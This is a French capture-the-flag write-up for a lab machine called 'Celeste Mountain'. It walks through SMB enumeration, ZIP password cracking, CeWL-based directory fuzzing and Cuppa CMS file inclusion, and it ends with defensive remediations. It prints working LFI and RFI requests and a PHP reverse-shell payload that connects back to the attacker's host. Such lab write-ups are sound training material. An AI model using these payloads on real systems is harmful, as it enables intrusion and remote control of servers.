# Celeste Mountain

- **Catégorie :** fuzzing
- **Difficulté :** hard (2000 pts)
- **Cible :** `10.10.0.5` (celeste_mountain)
- **Objectif :** récupérer le `user.txt`
- **Flag :** `EPI{********}`

> Thème : le jeu **Celeste**. **Madeline** gravit la montagne ; **Badeline** est sa part sombre, *« inside you all along »*. Tout le challenge joue sur cette misdirection Madeline ↔ Badeline (*« Part of me »*).

---

## Résumé de la chaîne d'exploitation

```
Scan Nmap  →  SSH (key-only) + Apache "My_RPG" + Samba (139/445)
  └─> énumération SMB  →  partage anonyme "anonymous"  →  fichier "passwords" (20 mots)
        │                 partage "badeline" (vrai compte Samba, protégé)
        └─> fuzz racine web  →  /starrynight/  →  secrets.zip (chiffré)
              └─> crack ZIP (John + wordlist "passwords")  →  mdp zip : Raptorsensei
                    └─> badeline_password.txt  →  P4r7_0f_m3  (mdp SMB de badeline)
                          └─> partage SMB "badeline"  →  secret-plan.txt (indice "cewl" + page Theo)
                                └─> CeWL sur la page Fandom Theo (via User-Agent)  →  wordlist
                                      └─> fuzz web  →  /theounderstars/  →  Cuppa CMS (/admin)
                                            └─> LFI Cuppa (alertConfigField.php)  →  /etc/passwd → user badeline
                                                  └─> RFI  →  RCE reverse shell (www-data)
                                                        └─> su badeline (P4r7_0f_m3)  →  user.txt  🏁
```

---

## Techniques utilisées

- Reconnaissance réseau (scan de ports/services)
- Énumération SMB/Samba (`nxc`, `smbclient`) — partages anonyme & authentifié
- Analyse du comportement Samba (`map to guest = Bad User` → faux positifs `(Guest)`)
- Fuzzing web de répertoires (ffuf) — racine puis répertoire caché
- Cassage d'archive ZIP protégée (`zip2john` + John, wordlist ciblée)
- Génération de wordlist contextuelle (**CeWL**) + contournement anti-bot (User-Agent)
- Exploitation **Cuppa CMS** : LFI puis RFI (`alertConfigField.php?urlConfig=`)
- Exécution de code distante (reverse shell) via RFI
- Stabilisation de shell (`pty.spawn`) + pivot latéral (`su` avec mot de passe récupéré)
- Analyse des rabbit holes / misdirection thématique (Madeline vs Badeline)

## Outils utilisés

`nmap`, `nxc` (netexec), `smbclient`, `ffuf`, `unzip`, `zip2john`, `john`, `cewl`, `curl`, `python3`, `nc`, `su`

---

## 1. Reconnaissance — scan Nmap

```bash
nmap -sC -sV -T4 10.10.0.5
```

```
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH ... (protocol 2.0)
80/tcp  open  http        Apache httpd 2.4.68 ((Debian))
|_http-title: My_RPG
139/tcp open  netbios-ssn Samba smbd
445/tcp open  netbios-ssn Samba smbd
```

**Analyse :** trois surfaces — HTTP (Apache), **Samba** (139/445), et SSH. Point capital vérifié plus tard : le **SSH est en authentification par clé uniquement** (un `hydra ssh` renvoie *« does not support password authentication, method reply 4 »*). Un mot de passe seul ne suffira donc jamais pour SSH — il faudra un shell local ou une clé.

Un commentaire dans le code source de la page rappelle le thème et pointe vers Samba :

```html
<!-- Note to self: securise the samba share so no one can access my private emails. -->
```

---

## 2. Énumération SMB — le partage anonyme et le compte `badeline`

```bash
smbclient -L //10.10.0.5/ -N
```

```
Sharename       Type      Comment
anonymous       Disk
badeline        Disk
```

Le partage **`anonymous`** est accessible sans authentification et contient un fichier `passwords` :

```bash
smbclient //10.10.0.5/anonymous -N -c 'get passwords'
cat passwords
```

```
Plasticfokali
boysoul
...
Raptorsensei
...
gray            (20 entrées)
```

**Piège à ne pas suivre :** un spray de ces mots de passe sur `badeline` échoue (`STATUS_LOGON_FAILURE` pour les 20), et un spray sur `madeline` renvoie `(Guest)`. Ce `(Guest)` est un **faux positif** : Samba est configuré en `map to guest = Bad User`, donc **tout username inexistant est rabattu en invité**. Conclusion :
- `badeline` = **vrai compte Samba** (d'où le `LOGON_FAILURE`, pas de mapping guest), mais aucun des 20 mots n'est le bon *tel quel*.
- `madeline` n'existe pas comme compte Samba.

La liste `passwords` n'est donc pas la clé directe du compte : c'est en réalité une **wordlist** destinée à un cassage (cf. §4).

---

## 3. Fuzzing de la racine web — `/starrynight/` & `secrets.zip`

```bash
ffuf -w SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt \
     -u http://10.10.0.5/FUZZ -t 50 -ic
```

Découverte du répertoire **`/starrynight/`** (thème Celeste), exposant une archive **`secrets.zip`** :

```bash
wget http://10.10.0.5/starrynight/secrets.zip
unzip -l secrets.zip
#  badeline_password.txt   (protégé par mot de passe)
```

---

## 4. Cassage de l'archive ZIP (John + wordlist SMB)

L'archive est chiffrée. On croise les deux trouvailles : la wordlist `passwords` du partage anonyme sert à casser le ZIP.

```bash
zip2john secrets.zip > secrets.hash
john --wordlist=passwords secrets.hash
```

```
Raptorsensei     (secrets.zip/badeline_password.txt)
```

**Mot de passe du ZIP :** `Raptorsensei` (l'une des entrées « suspectes » de la liste qui ressemblaient à des pseudos). Extraction :

```bash
unzip -P Raptorsensei secrets.zip
cat badeline_password.txt
```

```
P4r7_0f_m3
```

**Mot de passe de `badeline` obtenu :** `P4r7_0f_m3` (*« Part of me »* — Badeline est une partie de Madeline).

---

## 5. Partage SMB privé de `badeline` → indice CeWL

```bash
smbclient //10.10.0.5/badeline -U 'badeline%P4r7_0f_m3' -c 'ls'
#  secret-plan.txt
```

```
It seems people are trying to hack me down!
Never mind this, they'll never be **cewl** enough to find the hidden directory
Remember to use this page: https://celestegame.fandom.com/wiki/Theo
```

**Deux indices en gras :**
- **`cewl`** → l'outil **CeWL**, qui génère une wordlist à partir des mots d'une page web.
- **`hidden directory`** + l'URL de la page **Theo** → il faut *cewl* cette page puis **fuzzer** un répertoire caché avec la wordlist obtenue.

---

## 6. Génération de la wordlist (CeWL) + contournement anti-bot

La page Fandom est derrière **Cloudflare** (*« Enable JavaScript and cookies to continue »*) : un CeWL brut ne ramène que le message anti-bot. On passe un **User-Agent de navigateur** pour récupérer le vrai contenu :

```bash
cewl -d 2 -m 4 -a \
     --ua "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0" \
     https://celestegame.fandom.com/wiki/Theo -w theo_words.txt

wc -l theo_words.txt      # ~5452 mots
```

---

## 7. Fuzzing avec la wordlist Theo → `/theounderstars/`

```bash
ffuf -w theo_words.txt -u http://10.10.0.5/FUZZ -t 50 -ic
```

```
theounderstars   [Status: 301]
```

Le répertoire **`/theounderstars/`** (thème « Theo under the stars ») expose une page badeline et, surtout, un commentaire HTML fatal :

```html
<!-- I need to update the version of Cuppa CMS, don't want to let this RFI hanging there... -->
```

Un fuzz du répertoire révèle l'interface d'administration **Cuppa CMS** :

```bash
ffuf -w SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt \
     -u http://10.10.0.5/theounderstars/FUZZ -t 50 -ic
#  admin   [Status: 301]
```

---

## 8. Cuppa CMS — LFI via `alertConfigField.php`

Cuppa CMS souffre d'une vulnérabilité connue d'inclusion de fichier (LFI **et** RFI) dans `alerts/alertConfigField.php`, via le paramètre `urlConfig` (aucune authentification requise).

**LFI** — lecture de fichier local (le `../` remonte l'arborescence) :

```bash
curl -s "http://10.10.0.5/theounderstars/admin/alerts/alertConfigField.php?urlConfig=../../../../../../../../etc/passwd"
```

```
root:x:0:0:root:/root:/bin/bash
...
badeline:x:1000:1000::/home/badeline:/bin/bash
```

**Analyse :** le **seul vrai compte utilisateur** est `badeline` (uid 1000, shell `/bin/bash`). La lecture de sa clé SSH privée échoue en revanche (`/home/badeline/.ssh/id_rsa` renvoie vide) : `www-data` n'a pas les droits sur le home privé de badeline. La LFI ne suffit donc pas → il faut de l'exécution de code.

---

## 9. Cuppa CMS — RFI → RCE (reverse shell www-data)

Le même paramètre `urlConfig` accepte une **URL distante** (`allow_url_include`) → on fait inclure un payload PHP hébergé sur la machine d'attaque (**Remote File Inclusion**).

**Sur Kali** — payload + serveur HTTP (`10.8.0.237` = IP côté VPN) :

```bash
echo '<?php system("bash -c '"'"'bash -i >& /dev/tcp/10.8.0.237/4444 0>&1'"'"'"); ?>' > shell.php
python3 -m http.server 8000 &
```

Listener :

```bash
nc -lvnp 4444
```

Déclenchement de la RFI :

```bash
curl -s "http://10.10.0.5/theounderstars/admin/alerts/alertConfigField.php?urlConfig=http://10.8.0.237:8000/shell.php"
```

→ shell reçu en tant que `www-data` :

```
connect to [10.8.0.237] from ... 
www-data@celeste_mountain:/var/www/html/theounderstars/admin/alerts$
```

---

## 10. Pivot vers badeline & récupération du flag

Stabilisation du shell puis passage sur `badeline` (SSH refusant les mots de passe, on utilise `su` **localement** avec le mot de passe cassé au §4) :

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
su badeline          # P4r7_0f_m3
```

```bash
cd ~ && ls -la
cat user.txt
```

```
EPI{********}
```

🏁 **Challenge validé.**

> À noter dans le home pour la suite (root.txt) : `.reminder.sh` (propriété **root**) et un dossier `share/` — pistes probables d'escalade de privilèges.

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais exposer de secrets sur un partage anonyme** : la wordlist `passwords` et l'archive `secrets.zip` (avec le mot de passe de badeline dedans) ne devaient jamais être accessibles. Désactiver l'accès invité Samba (`guest ok = no`, `map to guest = never`) et cloisonner les partages.
- **Le `map to guest = Bad User` masque les erreurs et facilite l'énumération** : préférer un rejet net des authentifications invalides.
- **Ne pas protéger une archive avec un mot de passe présent dans une wordlist voisine** : ici le ZIP tombe instantanément.
- **Mettre à jour / retirer Cuppa CMS** : la LFI/RFI de `alertConfigField.php` est publique et triviale. Bloquer l'inclusion de fichiers distants (`allow_url_include = Off`, `allow_url_fopen = Off`) et valider strictement tout paramètre passé à `include`/`require`.
- **Désactiver le directory listing** et ne pas laisser d'indices exploitables en commentaire HTML.
- **Sécurité par l'obscurité inefficace** : `/starrynight/`, `/theounderstars/` étaient « cachés » mais retrouvés par fuzzing (dont un répertoire dérivé d'une wordlist CeWL contextuelle).
- **Cloisonner les mots de passe** : le mot de passe SMB de badeline servait aussi de mot de passe système (`su`). Un secret par service.
- **Faire tourner le serveur web avec le moins de privilèges possible** et surveiller les inclusions distantes / connexions sortantes inattendues (le reverse shell part de `www-data`).
